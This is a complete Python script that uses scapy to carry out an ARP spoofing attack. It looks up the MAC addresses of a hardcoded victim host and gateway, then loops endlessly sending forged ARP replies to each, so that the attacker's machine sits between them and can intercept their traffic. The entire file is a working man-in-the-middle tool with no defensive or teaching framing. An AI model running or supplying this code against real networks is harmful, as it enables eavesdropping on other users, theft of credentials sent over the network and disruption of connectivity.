import scapy.all as scapy
from time import sleep
# import sniffer

# scapy.conf.iface = r'\Device\NPF_{164B9E60-FC9B-465E-B76B-08C10EFB2839}'
scapy.conf.iface = 'Ethernet'

def spoof(target_ip, target_mac, spoof_ip):
    #                             (dest ip       , dest mac        , source ip    , response type)
    spoofed_arp_packet = scapy.ARP(pdst=target_ip, hwdst=target_mac, psrc=spoof_ip, op='is-at')
    scapy.sendp(scapy.Ether(dst=target_mac) / spoofed_arp_packet, verbose=0)
    # scapy.send(spoofed_arp_packet, verbose=0)

def get_mac(ip):
    arp_request = scapy.Ether(dst="ff:ff:ff:ff:ff:ff") / scapy.ARP(pdst=ip)
    reply, _ = scapy.srp(arp_request, timeout=3)
    
    if reply:
        return reply[0][1].src
    return None

def wait_till_mac_found(ip):
    mac = None
    while not mac:
        mac = get_mac(ip)
        if not mac:
            print(f'mac address for {ip} not found')
    print(f'target mac address is {mac}\n\n')
    return mac

target_ip = '192.168.1.227'
gateway_ip = '192.168.1.1'

target_mac = wait_till_mac_found(target_ip)
gateway_mac = wait_till_mac_found(gateway_ip)

while True:
    spoof(target_ip, target_mac, gateway_ip)
    spoof(gateway_ip, gateway_mac, target_ip)
    print('spoofing is active')
    # sleep(1)
